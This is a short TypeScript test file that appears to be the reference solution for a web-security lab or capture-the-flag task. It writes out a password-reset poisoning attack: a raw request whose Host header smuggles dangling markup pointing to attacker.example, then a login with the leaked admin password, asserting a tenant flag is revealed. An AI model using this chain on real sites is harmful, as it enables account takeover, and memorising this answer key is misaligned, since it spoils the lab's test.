import { assert, type Ctx } from '../../cli/harness.ts';
const send = async (c: Awaited<ReturnType<Ctx['enter']>>, request: string) => ({
  text: String((await c.post('/api/raw', { request })).json().response),
});

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await send(
    c,
    'POST /forgot HTTP/1.1\nHost: www.northwind.example:\'<a href="//attacker.example/?\nContent-Length: 14\n\nusername=admin',
  );
  const password = /password: (\w+)/.exec((await c.get('/api/attacker-log')).text)![1]!;
  const form = 'username=admin&password=' + password;
  const r = await send(
    c,
    'POST /login HTTP/1.1\nHost: www.northwind.example\nContent-Length: ' +
      form.length +
      '\n\n' +
      form,
  );
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
